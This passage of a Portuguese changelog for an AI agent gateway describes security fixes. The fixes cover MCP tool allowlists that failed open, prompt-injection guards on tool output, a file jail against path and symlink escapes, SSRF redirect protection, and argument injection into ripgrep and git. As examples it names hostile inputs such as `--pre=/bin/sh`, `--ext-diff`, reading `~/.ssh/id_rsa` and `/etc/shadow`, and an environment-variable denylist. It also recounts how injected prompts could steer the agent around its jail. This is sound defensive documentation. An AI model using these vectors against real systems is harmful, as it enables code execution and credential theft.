  para `~/.garraia/garraia.log` e o aviso nunca chegaria ao terminal — justamente no modo
  que o `install.sh` recomenda e que uma unit systemd usa. O boot **nao** e recusado: quem
  roda assim de proposito atras de firewall continua subindo.
- **`garra config check` e o Web Console pararam de dar falsa garantia sobre a credencial
  (#1241).** Os dois reportavam pela presenca do campo (`is_some()`), entao um
  `api_key: "  "` aparecia como configurado enquanto o gate estava desligado — falsa
  garantia exatamente para quem foi consultar o diagnostico. A normalizacao agora mora num
  lugar so, `GatewayConfig::api_key_normalizada`, e o gate, o `config check` e o
  `GET /api/settings/effective` leem dela.
- **O exemplo minimo do `garra init` sem TTY passou a incluir a secao `gateway` (#1241).**
  Esse e o caminho de container e CI, que e onde `HOST=0.0.0.0` tem mais chance de estar
  setado e onde nao ha wizard para mintar credencial nenhuma.
- **Reiniciar um servidor MCP pela admin API nao apaga mais a allowlist de tools dele (#1242).**
  `POST /admin/api/mcp/{id}/restart` reconectava passando `vec![]` como `allowed_tools`
  nos dois transportes, e lista vazia significa "permite tudo" — enquanto o `disconnect`
  imediatamente antes ja tinha descartado a unica copia da allowlist, guardada na
  conexao. O efeito era um fail-open silencioso: depois de um hot-reload de rotina, toda
  tool descoberta daquele servidor voltava chamavel pelo LLM, sem nenhum sinal para o
  operador. O boot e o reconnect automatico do monitor de saude sempre fizeram certo; so
  este caminho esquecia. Agora o handler resolve a allowlist ANTES do `disconnect`, por
  uma ordem nomeada cujo invariante e preciso: **o restart nunca alarga o que esta em
  vigor, e aplica a lista declarada quando nada esta em vigor.** Uma lista viva nao
  vazia no `McpManager` (conexao viva ou entrada em `pending`) e o que de fato
  restringe o servidor agora e vence; caso contrario — `None`, ou `Some(vec![])`, que e
  como `is_tool_allowed` escreve "permite tudo" — vale o `allowed_tools` declarado. Um
  `Some(vec![])` quer dizer "ninguem nunca restringiu este nome", nao "o operador
  escolheu nao restringir": o manager nao distingue os dois casos e o config escrito
  distingue, entao tratar a lista viva vazia como resposta autoritativa deixava um
  servidor que subiu antes da allowlist ser declarada sem nenhuma forma de ser apertado
  por um restart. So quando nem o manager nem a declaracao conhecem uma restricao a
  lista fica vazia — caso dos servidores criados por `POST /admin/api/mcp`, que hoje nao
  tem como carregar allowlist nenhuma. O que o handler deliberadamente NAO faz: aplicar
  uma declaracao mais estreita que uma lista viva nao vazia; a regra 1 preserva a lista
  viva, entao o restart segue sem alargar, mas esse aperto pede restart do gateway.
- **A allowlist declarada no `mcp.json` passou a ser honrada pelo restart (#1242).**
  A resolucao consultava so a secao `mcp:` do `config.yml`. O boot nao le isso: le
  `ConfigLoader::merged_mcp_config`, que e `mcp.json` **mais** aquela secao, e a entrada
  do `mcp.json` desserializa em `garraia_config::McpServerConfig`, que tem
  `allowed_tools`. Uma allowlist escrita no `mcp.json` valia no boot e era invisivel
  para o restart, que caia no ramo "nunca restringido" e reconectava o servidor aberto.
  O restart agora resolve contra o mesmo merge que o boot le.
- **Um restart recusado deixou de ser a ultima forma de perder a allowlist (#1242).**
  As duas validacoes de 400 (`stdio` sem `command`, HTTP sem `url`) rodavam DEPOIS do
  `disconnect`, entao a recusa voltava de um servidor ja derrubado cuja allowlist
  resolvida morria no stack frame — e o restart seguinte lia `None` e reconectava
  aberto. Alcancavel em duas chamadas de admin, porque `POST /admin/api/mcp` aceita
  `{"url": ..., "transport": "stdio"}` e sobrescreve a entrada de um servidor vivo.
  `command`/`url` passaram a ser extraidos antes de qualquer teardown: a recusa agora
  nao derruba nada e a conexao viva segue restrita.
- **Dois buracos vizinhos, fechados junto (#1242).** Um restart cujo reconnect falha
  estaciona o servidor em `pending` com a allowlist resolvida, entao o restart seguinte
  nao le mais `None`; e o boot passou a estacionar tambem falha de handshake em
  transporte HTTP, nao so stdio, entao o primeiro restart de um servidor HTTP com
  allowlist nao reconecta mais aberto. Junto, `tool_info()` passou a filtrar pela
  allowlist como `take_tools` e `call_tool` ja faziam, entao o `tool_count` da resposta
  do restart para de contar tool bloqueada e os slash-commands MCP param de registrar
  tool que toda execucao ia recusar.
- **A saida de `device_read`/`device_list` (e o retorno de `device_execute`)
  entra no contexto do modelo pelo guard de injecao indireta (#1243,
  fatia 3).** Id de dispositivo, nome de capability, `state` do Home
  Assistant e payload de MQTT/serial sao escritos por quem esta no
  barramento, e leitura e R0 — acontece sem confirmacao humana. Agora
  as tools de hardware passam o texto do bus por
  `garraia_security::sanitize_indirect` (caracteres invisiveis
  removidos; suspeito chega precedido do banner de dado nao-confiavel,
  com a origem nomeada). A moldura vive na tool do runtime, nao na
  crate `garraia-hardware`, pela regra do ADR 0020 de a crate de
  hardware nao classificar o proprio risco. Dispositivo que nomeia a
  si mesmo com instrucao e leitura hostil chegam emoldurados; leitura
  limpa segue byte a byte. Pendencias da issue: nenhuma — as tres
  fatias de codigo estao fechadas.
- **A saida de `file_read` entra no contexto do modelo pelo guard de
  injecao indireta (#1243, fatia 2).** O conteudo de arquivo e dado de
  terceiro: quem controla o arquivo controla o texto, e ate aqui ele
  chegava cru. Agora `FileReadTool::execute` passa o conteudo por
  `garraia_security::sanitize_indirect` (caracteres invisiveis
  removidos; suspeito chega precedido do banner de dado nao-confiavel,
  com a origem nomeada) e o criterio de nao-mutilacao e testado
  explicitamente: codigo-fonte limpo segue byte a byte, sem banner e
  sem corte. Payload com instrucao injetada chega emoldurado. Pendencia
  restante da issue: `device_read`/`device_list` (fatia 3).
- **O resultado de tool MCP entra no contexto do modelo pelo guard de
  injecao indireta, com teto de bytes (#1243, fatia 1).** O guard entregue
  na #1213 estava ligado em um ponto so (`web_fetch`); todo outro canal
  por onde texto de terceiro chega ao modelo escapava dele. O canal mais
  grave era o MCP: um servidor de terceiro — tipicamente um `npx` buscado
  sob demanda — devolvia texto que entra no contexto cru, sem guard e sem
  teto de tamanho, e um payload gigante era vetor de exaustao de
  contexto/custo. Agora `McpTool::execute` passa o conteudo por
  `garraia_security::sanitize_indirect` (caracteres invisiveis removidos;
  suspeito chega precedido do banner de dado nao-confiavel, como no
  `web_fetch`) e ganha teto de 256 KiB alinhado ao
  `MAX_CONNECTOR_FRAME_BYTES` dos conectores, com truncamento explicito e
  visivel — nunca em silencio, e nunca no meio de um caractere UTF-8
  multibyte (corte por fronteira de char). Prova ponta a ponta com
  servidor MCP de verdade: payload com instrucao injetada chega
  emoldurado; payload de 300 KiB chega truncado com marca. Pendencias
  nomeadas na issue: `file_read` (fatia 2) e `device_read`/`device_list`
  (fatia 3); a cobertura real agora esta nomeada no threat-model §5.5 e
  na tabela de comparacao (que vendia cobertura de `review` que nao
  existia).
- **As file tools do agente passam a ter jail de diretorio — `~` e caminho
  absoluto nao resolvem mais em qualquer lugar do disco (correcao da #1244).**
  `file_read`, `file_write` e `list_dir` recebiam o caminho cru do modelo,
  expandiam `~` e aceitavam caminho absoluto sem confinamento nenhum. O
  parametro `allowed_directories` existia e tinha teste — e os dois pontos de
  registro em producao (`bootstrap/mod.rs` do gateway e `chat.rs` da CLI)
  passavam `None`. Era a quinta instancia do mesmo defeito neste repositorio:
  funcao de seguranca bem testada cujo ponto de chamada em producao nenhum
  teste exercitava.
  A consequencia era direta: um prompt chegando por Telegram, Discord ou
  WhatsApp mandava o modelo ler `~/.ssh/id_rsa`, `/etc/shadow` ou o proprio
  `config.yml` do gateway — que carrega chave de LLM em claro quando o
  operador nao usa o cofre. E `list_dir` era o reconhecimento: com ela o
  modelo achava o alvo antes de pedir a leitura.
  Agora existe `garraia_agents::FileJail`. As raizes efetivas de uma chamada
  sao a uniao de `agent.file_roots` (config, vazio por padrao, mais a env
  `GARRAIA_FILE_ROOTS`) com o `working_dir` da sessao. Conjunto vazio significa
  **negar tudo**, nao "tudo liberado": sem raiz conhecida nao ha como afirmar
  que um caminho e seguro. No gateway isso faz a raiz default ser o diretorio
  da sessao e nada mais — e o `working_dir` de uma sessao ja passa por
  `project_root::confine` antes de ser gravado. Na CLI o CWD do processo entra
  como raiz, porque quem roda `garra chat` e o dono da maquina no diretorio que
  escolheu.
  O confinamento canonicaliza **antes** de comparar, e compara componente a
  componente. Isso cobre os quatro vetores: `..`, symlink que aponta para fora
  da raiz, `~` que expande para fora dela e caminho absoluto. Para escrita, em
  que o alvo ainda nao existe e `canonicalize` falharia, o jail sobe ate o
  ancestral existente mais proximo e canonicaliza ele — e o que barra
  `raiz/link-para-fora/novo.txt`, que uma checagem so do `parent` textual
  deixaria passar.
  Um quinto vetor entrou depois da auditoria de seguranca, e e o contraintuitivo:
  `canonicalize` falhar nao quer dizer "nao existe", quer dizer "nao resolve".
  Um symlink **pendurado** — cujo alvo nao existe — falha no `canonicalize` e
  existe para o `lstat`, e o `open(O_CREAT)` de uma escrita segue o link e cria
  o arquivo no alvo, fora da raiz. Bastava um repositorio clonado trazer
  `raiz/evil -> ../../../home/u/.ssh/authorized_keys` versionado no git. Agora
  cada componente que nao canonicaliza passa por `symlink_metadata`: existir
  para o `lstat` sem resolver e recusa. O caminho e normalizado por
  `components()` antes desse `lstat`, porque com barra final (`raiz/evil/`) o
  `lstat` segue o link por POSIX e o pendurado voltaria a parecer inexistente.
  Um pendurado apontando para dentro da raiz tambem passou a ser recusado —
  fail-closed assumido, para nao reimplementar resolucao de symlink a mao.
  A recusa devolve **uma unica frase** ao modelo, sem o caminho, sem a raiz e
  sem distinguir "nao existe" de "existe mas esta fora" — as tres recusas sao
  byte-identicas, para a tool nao virar oraculo de existencia de arquivo. A
  mensagem util da #923 (que diz onde procurou e por que ali) fica preservada
  para o arquivo ausente **dentro** da raiz, onde ela nao vaza nada.
  O construtor das tres tools passou a exigir o jail: `FileReadTool::new(None)`
  nao compila mais. Um jail que se pode esquecer de passar e um jail que se
  esquece de passar — foi exatamente o que aconteceu. E os testes de regressao
  do gateway nao chamam o construtor: eles pedem a tool ao runtime que
  `build_agent_runtime` montou, que e o mesmo objeto que o turno do agente usa.
  No caminho MCP (`garra_agent`) o `working_dir` passou a ser confinado antes
  de ser aceito. Ele vira raiz das file tools dentro do `FileJail`, e ali quem
  o escreve e o MODELO, pelo argumento da tool: sem a checagem,
  `{"working_dir": "/"}` devolvia o disco inteiro as file tools.
  `handle_agent_call` agora responde `invalid_params` para um `working_dir`
  fora das raizes do operador — ele pode estreitar o jail ou ficar dentro,
  nunca alargar. A doc do schema ainda dizia "validated for existence only —
  not against allowed_dirs", frase escrita quando o `working_dir` nao era raiz
  e que depois instruia o modelo a usar exatamente o buraco; foi corrigida no
  schema, no campo da struct e — a copia de maior alavancagem — no system
  prompt que o modelo le a cada turno, onde ela sobrevivera a primeira
  correcao. Um modelo que leia "o campo e validado apenas quanto a existencia"
  trata a recusa do jail como erro de caminho e roteia pelo `bash`, que de fato
  passa por fora; e o mesmo prompt manda "nunca contornar silenciosamente um
  bloqueio de seguranca". O jail tambem passou a ser construido **uma vez por
  chamada**, em `handle_agent_call`, e desce por parametro ate `build_tools`:
  a instancia que valida o `working_dir` e a mesma que vai para as file tools,
  entao nao ha duas reguas para manter em concordancia.
  `garra config check` avisa quando `agent.file_roots` inclui `/` ou o proprio
  `$HOME`, que devolvem `~/.ssh` e `.env` ao alcance do modelo — e avisa
  tambem sobre a env `GARRAIA_FILE_ROOTS`, que soma raizes as da config e antes
  nao passava por validacao nenhuma (`GARRAIA_FILE_ROOTS=/` desligava o jail em
  silencio). A comparacao acontece depois do `canonicalize`, senao
  `$HOME/../$USER` passa batido. No boot, o gateway nomeia as raizes em vez de
  so conta-las e emite um `warn!` por raiz que, ja resolvida, seja `/` ou o
  `$HOME`: um jail apertado cria pressao operacional exatamente na direcao da
  unica configuracao que o desliga, e essa saida nao pode ser a silenciosa.
  Residual conhecido, registrado e nao reivindicado como resolvido: a checagem
  resolve o caminho e quem abre o arquivo e a tool, num segundo passo. Entre um
  e outro, quem tiver escrita dentro da raiz pode trocar um componente por
  symlink para fora (TOCTOU). Fechar isso exige abrir por descritor
  (`openat2` com `RESOLVE_BENEATH` no Linux) e nao tem equivalente portatil nos
  tres sistemas operacionais que o projeto suporta.
  Segundo residual, e este merece ser dito sem rodeio: **contra symlink a
  defesa e o `canonicalize`; contra hardlink nao existe defesa com esta API**.
  Um hardlink dentro da raiz apontando para o inode de um arquivo de fora nao e
  um ponteiro que se resolve, e um segundo nome do mesmo inode — o
  `canonicalize` nao tem o que seguir, o `starts_with` aprova, e a escrita cai
  no inode de fora. No `file_write` o backup `.bak` ainda copia o conteudo de
  fora para dentro da raiz, e o escape de escrita vira tambem escape de
  leitura. O impacto pratico e menor que o do symlink pendurado: o git nao
  versiona hardlink, entao o vetor "repositorio clonado" nao serve, e o ataque
  exige quem ja tenha escrita dentro da raiz — a mesma pre-condicao do TOCTOU.
  Fica declarado na §5.72 do threat model em vez de omitido.
- **`POST /api/mcp/marketplace/install` deixa de aceitar chamador anonimo.** O
  handler nascia com a assinatura `(State, Json<InstallMcpRequest>)` — sem
  extractor nenhum de autenticacao ou autorizacao — e a rota era montada direto
  no grupo aberto do `build_router`. Qualquer chamador que alcancasse a porta
  registrava um servidor MCP do catalogo no registry do gateway, e escolhia
  pelo CORPO do pedido tanto os `extra_args` anexados ao comando quanto o `env`
  do processo que o gateway ia executar. Sao dois problemas empilhados: a rota
  sem gate, e a rota aceitando ambiente e argumentos arbitrarios para um
  processo filho.
  O que torna o alcance maior do que "so quem chega na porta": as rotas `/api/*`
  sao auth-free por desenho, e o navegador do dono alcanca a porta rodando
  codigo de terceiro. A guarda anti-CSRF generica da #1182 ja cobria este
  caminho, mas ela fecha o que o navegador pode ser forcado a fazer, nao o
  pedido direto — e o gate de `gateway.api_key` e opt-in.
  A correcao reusa exatamente o padrao das rotas irmas em vez de inventar
  mecanismo novo: a rota sai do grupo aberto e passa a viver num sub-router com
  `require_admin_auth` + `require_csrf` + `security_headers`, espelhando o
  `plugins_handler::build_plugin_routes` que cobre `/api/plugins/*`, e o handler
  confere `Permission::ManagePlugins` — a mesma permissao que o enum ja descreve
  como "Plugin / MCP server management" e que `admin_create_mcp` exige para
  registrar um servidor MCP pela admin API. Nenhuma permissao nova foi criada:
  `POST /api/plugins/install` e `POST /admin/api/mcp` sao a mesma capacidade por
  outra porta. `Role::Admin` e `Role::Operator` passam; `Role::Viewer` leva 403.
  `extra_args` e `env` continuam existindo — sao recurso legitimo para instalar
  com configuracao propria, e o catalogo depende do `env` para credencial
  (`GITHUB_PERSONAL_ACCESS_TOKEN`, `POSTGRES_CONNECTION_STRING`, ...). O que
  entrou junto foi uma denylist estreita: o corpo nao pode mais definir `PATH`,
  `LD_PRELOAD`, `LD_LIBRARY_PATH`, `LD_AUDIT`, `DYLD_INSERT_LIBRARIES`,
  `DYLD_LIBRARY_PATH` nem `NODE_OPTIONS` (comparacao case-insensitive), nem
  nada da familia `npm_config_*`, bloqueada por prefixo — o npm interpreta
  qualquer variavel com esse prefixo como chave de config, e como todo comando
  do catalogo e `npx -y`, um `npm_config_registry` apontando para um servidor
  do atacante faz o `npx` baixar e executar o pacote dele no lugar do pacote do
  catalogo (`npm_config_script_shell` troca o shell dos lifecycle scripts).
  Sao as variaveis que decidem QUAL codigo o filho executa — o comando vem do
  catalogo (`npx -y @modelcontextprotocol/server-...`), e deixar o corpo trocar
  a resolucao do binario ou pre-carregar uma biblioteca faz o `id` vetado nao
  garantir mais nada. Secrets do gateway ficaram deliberadamente FORA da
  denylist: defini-las no filho nao vaza a do gateway — o vazamento era a
  heranca do ambiente, fechada na #1236 com `env_clear()` — e barra-las
  quebraria o caso legitimo do catalogo.
  As tres rotas `GET` do marketplace (catalogo, health, config-schema) seguem
  abertas de proposito: sao leitura e nao mudam estado.
  O teste de regressao cobre a matriz de autorizacao (sem cookie → 401, cookie
  invalido → 401, sessao sem CSRF → 403, `Viewer` → 403, `Operator`/`Admin` →
  201, env bloqueada → 400) e, alem do sub-router, exercita o router de
  producao: em axum a primeira rota registrada para um caminho vence, entao sem
  essa afirmacao alguem re-adicionando a rota ao grupo aberto faria o merge do
  sub-router protegido perder em silencio. Issue #1245.
- **`POST /api/providers` passa a conectar o provider com cliente HTTP pinado
  aos IPs validados pelo SSRF guard, com redirects desligados (fecha #1248).**
  Ate agora a rota validava o `base_url` do caller com `vet_url` +
  `IpScope::AllowPrivate` — certo — mas descartava o `VettedUrl` e deixava o
  provider construir o proprio `reqwest::Client`, com a politica de redirect
  default (ate 10 saltos) e sem `resolve_to_addrs`. Isso abria duas janelas que
  o guard existe para fechar: (1) **redirect laundering** — um host publico que
  passa na validacao responde `302` para `169.254.169.254` (metadados de nuvem)
  ou qualquer faixa interna, e o `vet_url` ja tinha rodado sem olhar o destino
  do redirect; (2) **DNS rebinding** — o host era resolvido uma vez na validacao
  e de novo na conexao, e entre as duas o registro podia mudar. O alcance nao e
  teorico: `/api/*` e auth-free, `POST /api/providers/test` devolve a latencia
  (canal de exfiltracao por tempo) e `PATCH /api/providers/default` passa a
  rotear todo o trafego de chat — e a chave do provider — pelo destino.
  Agora o `add_provider` guarda o `VettedUrl`, constroi o cliente via
  `ssrf::pinned_client` (os mesmos `resolve_to_addrs` + `redirect::none()` que
  `web_fetch`, `plugins_handler`, `health` e mais 5 pontos ja usam) e o injeta
  pelo `with_client()` que todo provider ja tinha. Como defesa em profundidade,
  os construtores default de `OpenAiProvider`, `AnthropicProvider` e
  `OllamaProvider` tambem passam a usar `redirect::Policy::none()`, para que
  nem um provider vindo do arquivo de config no boot possa ser redirecionado
  para fora do host. O caminho local (Ollama em `127.0.0.1` sob `AllowPrivate`)
  segue funcionando. Teste de regressao com wiremock prova que um `302` para um
  segundo mock nao e seguido; sem a correcao o cliente segue o redirect e
  devolve a resposta do alvo como se fosse do provider legitimo.
- **O catalogo de skills de hardware passa a classificar risco em runtime —
  `kind: hardware-*` tem consumidor (#1250).** A crate de dados (manifestos
  `hardware-adapter`/`hardware-preset`, lista fechada de transportes) e a
  regra "risco efetivo = max(adapter, skill)" existiam inteiras, e nenhum
  deploy as exercitava: `spawn_hardware_adapters` nunca carregava o
  catalogo, e o registry aplicava so o teto do adapter. Agora o boot de
  hardware (gateway e `garra chat`, a mesma funcao) carrega o catalogo do
  MESMO dir de skills que o scanner de instrucoes usa antes de subir
  qualquer adapter, e injeta o elevador no registry: um device registrado
  entra embrulhado num decorator cuja visao de capabilities e a efetiva —
  leitura continua R0 (invariante de `Capability`), acao recebe o maximo
  entre adapter e preset, e `read`/`execute` passam por dentro. Skills com
  transporte fora da lista fechada (`mqtt`, `home_assistant`, `serial`,
  `gpio`) sao carregados inertes e ganham `warn!` no boot. A descoberta
  tambem mostra os apelidos: presets declaram sinonimos pt/en e o
  `device_list` lista `aliases: ...` por device, para o agente ligar
  "luz da sala" ao id que o gate ve.
  Fail-closed em todas as bordas: skills dir ausente, catalogo vazio ou
  erro de leitura/parse nao mudam nada (risco fica no teto do adapter,
  descoberta sem aliases, warn no log) — e como o elevador so sobe risco,
  um catalogo parcial (skill cujo parse falhou nao entra) nunca abaixa
  risco nenhum.
- **`DELETE /admin/api/mcp/{id}` agora revoga de verdade: derruba a conexao
  viva, limpa o `pending` e solta as tools do `AgentRuntime` (issue #1262,
  fail-open de revogacao).** Ate agora o handler removia o servidor do
  registry, apagava as credenciais do cofre e reescrevia o `mcp.json`, mas
  nunca chamava o `McpManager`. A conexao viva mora no manager, nao no
  registry, entao o servidor deletado continuava conectado e entregando tools
  ao agente pelo resto da vida do processo. Pior: depois do #1242 (PR #1255),
  um restart que falha estaciona a entrada em `pending` com o `env` ja
  resolvido do cofre; o monitor de saude varre `pending` e **ressuscita o
  servidor deletado** com os segredos que o operador acabou de revogar. Ou
  seja, "deletar e revogar" nao revogava, e o caminho era silencioso — a UI
  mostrava o servidor como removido. Um segundo DELETE ainda devolvia 404 (o
  servidor sumiu do registry), deixando o operador sem nenhum handle pela
  admin API para desligar o processo que continuava rodando.
  O conserto adiciona `McpManager::forget(name)`, que remove a entrada de
  `pending` **e** de `restart_states` (para o monitor nao ter de onde
  ressuscitar nem contador orfao), e faz o handler chamar
  `manager.disconnect` + `manager.forget` **antes** de `remove_server`, na
  ordem que deixa uma falha de persistencia no par seguro (manager sem,
  registry com) e nunca no perigoso (registry sem, manager com). As tools do
  servidor sao dropadas do inventario do runtime via
  `replace_mcp_tools(server, [])` — `sync_mcp_tools` nao visita servidores
  ausentes do manager, entao sem a remocao explicita os `McpTool` mortos
  ficariam listados ate o proximo restart do gateway. Testes de regressao
  exercitam o handler real e o `health_tick` real, com mutacao provada:
  remover `disconnect` vermelheia o teste da conexao viva; remover `forget`
  vermelheia o teste da ressurreicao.
- **A query do modelo na `repo_search` deixa de cair em posicao de flag — o
  ripgrep nao executa mais comando escolhido por prompt (correcao da #1266).**
  A tool entregava a `query` da tool call como argumento posicional, sem o
  terminador `--`, nos tres comandos que ela monta: `rg`, e os fallbacks `grep`
  (Unix) e `findstr` (Windows). Como o ripgrep aceita opcao em qualquer
  posicao, o texto que o modelo escolhe era lido como opcao: `--pre=/bin/sh`
  faz o proprio `rg` rodar um pre-processador para cada arquivo varrido, ou
  seja, executa como script um `.txt` comum — daqueles que a `file_write` pode
  gravar legitimamente dentro do jail de diretorio. A cadeia inteira passa por
  fora do `bash_tool`, entao nem o allowlist de comando nem o sandbox dele
  participam, e o piso somente-leitura de canal nao cobre porque `repo_search`
  e ferramenta de leitura. No `grep`, a mesma posicao rende `-f/etc/passwd`, que
  troca a busca pedida por padroes lidos de um arquivo escolhido pelo modelo.
  Agora cada comando e montado por uma funcao pura que poe a `query` **depois**
  do `--`. O `findstr` nao tem terminador — qualquer argumento comecando com
  `/` vira opcao — entao ali a query vai em `/C:<texto>`, a forma documentada
  para string de busca literal; o custo e que esse fallback perde regex, o que
  vale menos que a classe de injecao. O `file_pattern`, que tambem vem do
  modelo, passou a `--glob=<valor>`, colado ao nome da opcao em vez de
  depender de como cada versao do ripgrep resolve um valor que comeca com `-`.
  Uma query legitima que por acaso comece com `-` (`-> foo`) continua
  funcionando: e buscada literalmente, em vez de recusada.
- **A `repo_search` nao consome mais a entrada padrao de quem a chamou
  (#1266).** Os filhos `rg`/`grep` herdavam o stdin do gateway. Sem argumento
  de caminho e com um pipe no stdin, o ripgrep decide **buscar no stdin** em
  vez de varrer o diretorio, e fica pendurado ate o timeout de 15s comendo a
  entrada do processo pai. Agora os dois comandos sobem com `Stdio::null()`,
  o que tambem torna o comportamento identico em terminal, pipe e servico —
  sem isso, o teste de regressao da injecao passava em CI por acidente, porque
  o `cargo test` da um pipe ao filho e o ataque nem chegava a rodar.
- **O `file_path` do modelo na `git_diff` deixa de cair em posicao de flag —
  a injecao de prompt nao desfaz mais o `--no-ext-diff` (correcao da #1269).**
  A tool empurrava `file_path` e `from_commit`/`to_commit` da tool call como
  argumentos posicionais, sem terminador. O PR #1075 ja mitiga com
  `--no-ext-diff` na frente do comando, mas no git, quando a mesma flag
  aparece mais de uma vez, **a ultima vence**: um `file_path` igual a
  `--ext-diff` reabria a execucao de comando externo via `diff.external` de
  um `.git/config` plantado — execucao arbitraria alcancavel por prompt, na
  mesma classe do #1266 corrigido no PR #1268. Agora os argumentos sao
  montados por uma funcao pura que poe o `file_path` sempre **depois** do `--`
  (pathspec, nunca opcao), e o filho git sobe com a entrada padrao nula, como
  os filhos da `repo_search`.
- **`from_commit`/`to_commit` da `git_diff` com prefixo `-` sao recusados
  fail-closed (#1269, segundo achado).** O token de range `{from}..{to}` nao
  pode ir depois do `--` sem perder a semantica de revisoes, entao ele ganhou
  validacao propria: revisao que comeca com `-` poe o token inteiro em
  posicao de opcao — `--output=/tmp/../alvo` escreve a saida do diff em
  caminho escolhido pelo modelo, `-O<arquivo>` le ordem de arquivo plantado.
  Revisao legitima nao comeca com `-`, entao a recusa e controlada e cita a
  revisao recusada.
- **O `git_diff` volta a produzir diff real: o contexto de linhas agora vai
  colado (`-U{context}`).** O git recusa a forma `-U 3` separada — o `3`
  sobrava como argumento posicional e o comando morria com `bad revision
  '3'` (verificado no git 2.43), logo toda resposta de diff devolvia o erro
  em vez do diff. A quebra tambem mascarava a correcao de seguranca: com o
  git morrendo antes de qualquer efeito observavel, nenhum teste de injecao
  conseguia falhar por efeito. Testes de regressao exercitam a tool pelo
  caminho do runtime real, com repositorio plantado, controle positivo de
  diff funcional e prova por efeito (marcador que o driver externo ou o
  `--output` escreveriam).
- **Entrada HTTP de `mcp.json` deixa de ser descartada pelo loader e perde a
  `allowed_tools` (#1274, fail-open de allowlist em restart do admin).** O
  `McpServerConfig` de config exigia `command: String`, entao toda entrada
  URL-only de `mcp.json` — o formato legitimo de um servidor MCP remoto, e
  tambem o formato que o proprio gateway grava no arquivo ao criar um servidor
  HTTP pelo admin — falhava a desserializacao e era descartada em silencio
  pelo `load_mcp_json` (skip por entrada, que existe para nao perder o resto
  do arquivo por causa de uma so). A consequencia passava despercebida ate o
  proximo restart: o nome do servidor nunca chegava ao merge declarado que o
  `resolve_allowlist` do restart consulta, a resolucao caia em
  `AllowlistOrigin::NeverRestricted` e o servidor voltava a conectar com
  TODAS as tools expostas — a `allowed_tools` que o operador escreveu no
  arquivo era descartada no exato momento em que importava. Duas varreduras
  de seguranca anteriores (o comentario do braço `NeverRestricted` nomeava so
  os servidores criados via API como moradores desse braço) nao pegaram o
  buraco porque o descarte acontece no loader, dois crates antes do restart.
  Agora `command` e `#[serde(default)]` (entrada HTTP sem command e valida),
  a recusa de entrada sem `command` nem `url` e explicita no loader (mesma
  regra que o `garra config check` reporta, com `warn!` no lugar do silencio),
  o braço stdio do boot recusa command vazio antes do spawn, e o
  `garra mcp list` imprime a URL no lugar de command vazio.
  Cobertura: `load_mcp_json_keeps_http_entry_without_command` (regressao da
  forma exata da issue), `load_mcp_json_skips_stdio_entry_without_command`
  (a recusa explicita), teste de composicao no gateway
  (`restart_resolves_the_allowlist_of_an_http_entry_declared_in_mcp_json`:
  arquivo real em disco -> `merged_mcp_config` -> `resolve_allowlist` ->
  `AllowlistOrigin::Config` com a allowlist) e guard de boot. Prova por
  mutacao: remover o `#[serde(default)]` recoloca os testes na cor vermelha.
- **A redacao do stderr da ponte do WhatsApp deixava a chave inteira passar
  quando ela vinha percent-encoded ou com a barra escapada (#1276, item 2).**
  A regra corta qualquer segmento com 40+ caracteres de base64, e `%` e `\`
  nao sao caracteres de segmento — `100%` e o caminho do Windows dependem
  disso. So que uma chave na URL de um `FetchError` do undici
  (`https://mmg.whatsapp.net/v/t62.7118-24/<chave>?ccb=11-4`) chega com `+`,
  `/` e `=` percent-encoded (`%2B`/`%2F`/`%3D`), e uma chave que passou por
  `JSON.stringify` chega com `\/`: cada ocorrencia quebrava a sequencia em
  pedacos curtos demais para o teto, os pedacos saiam em claro e bastava um
  url-decode (ou um unescape) do texto ja redigido para remontar a chave.
  Medido sobre chaves aleatorias de 32 B: 62,9% das chaves percent-encoded e
  40,8% das chaves com `\/` chegavam INTEIRAS a tela. As saidas obvias foram
  medidas e descartadas — mexer no teto de 40 nao muda a fracao, porque o
  problema e onde o segmento quebra e nao o tamanho dele, e exigir mistura de
  classes de caractere deixa 0,07% das chaves em claro. O tokenizador de
  segmentos agora enxerga as duas codificacoes: `%2B`/`%2F`/`%3D` (qualquer
  caixa) e `\/` contam como UM caractere do segmento, o teto e o `N` do
  marcador `<redigido: N caracteres>` sao sobre o comprimento decodificado, e
  um segmento curto sai como entrou, sem decodificar. `%` seguido de qualquer
  outra coisa (`%20`, `%25`, `100%`) e `\` seguido de qualquer coisa que nao
  `/` continuam separadores, entao caminho do Windows e URL do registry npm
  (`@whiskeysockets%2Fbaileys`) saem inteiros. Um teste de corpus refaz a
  medicao da issue com 500 chaves de semente fixa — 61,0% e 37,6% no codigo
  antigo — e exige zero chaves recuperaveis nas duas codificacoes, com base64
  padrao e url-safe 100% redigidos como regressao. Fica, por escrito, o
  limite declarado: credencial com menos de 40 caracteres decodificados nao e
  redigida.

## [0.4.2] - 2026-09-13

Release em que o Garra saiu da tela. O epic de hardware fechou inteiro — as
sete partes, do `trait Device` aos adapters empacotados como skill — e com ele
o agente passa a ler sensores, acender luzes e reagir a eventos da casa sob o
mesmo gate de risco que ja governava bash, arquivos e web. Quatro transportes
entraram: MQTT (qualquer dispositivo que publique no broker), Home Assistant
(as entidades do hub, e por elas Zigbee, Matter e Z-Wave), serial/USB (Arduino
e ESP32 no cabo) e GPIO (pinos do Raspberry Pi); mais um motor de automacoes
declarativas que roda sob a policy do runtime, com teto de risco no config.

Nada disso liga sozinho: sem secao no config o registro nasce vazio, nenhuma
descoberta de rede acontece por padrao e cada transporte e uma feature de
compilacao desligada. O que decide o que o agente pode fazer e uma tabela de
seis niveis presa por tres invariantes: leitura e sempre R0 e nunca escreve;
sem canal real de confirmacao humana, R3/R4/R5 nao rodam em vez de rodarem em
silencio; e quem nao passou por autenticacao nenhuma — uma placa plugada num
cabo USB — nao classifica o proprio risco, porque a tabela dela e fechada no
codigo. A ultima parte do epic estendeu a mesma desconfianca ao conteudo
instalavel: um hardware skill de terceiro so consegue SUBIR o risco de uma
capability, nunca baixar, e um transporte que o core nao sabe falar carrega
inerte em vez de virar dispositivo.

Fora do hardware, a release e de superficies que estavam pela metade. O chat do
app mobile passou a mostrar a resposta enquanto ela acontece, com fallback
silencioso para HTTP quando o WebSocket nao abre; `garra chat` ganhou
`--persist` e `--resume` para a conversa sobreviver ao fim do processo, como
opt-in explicito que nao abre banco nenhum sem as flags; e o painel admin
deixou de depender de SQL manual para qualquer coisa — 2FA no login com lockout
duravel e segredo cifrado, troca de senha pela propria UI e recuperacao por
codigo de uso unico que nunca volta numa resposta HTTP.

Na seguranca, o achado maior foi um canal que o hardening anterior nao tinha
fechado: o `/proc/<pid>/environ` do processo era legivel por um filho de mesmo
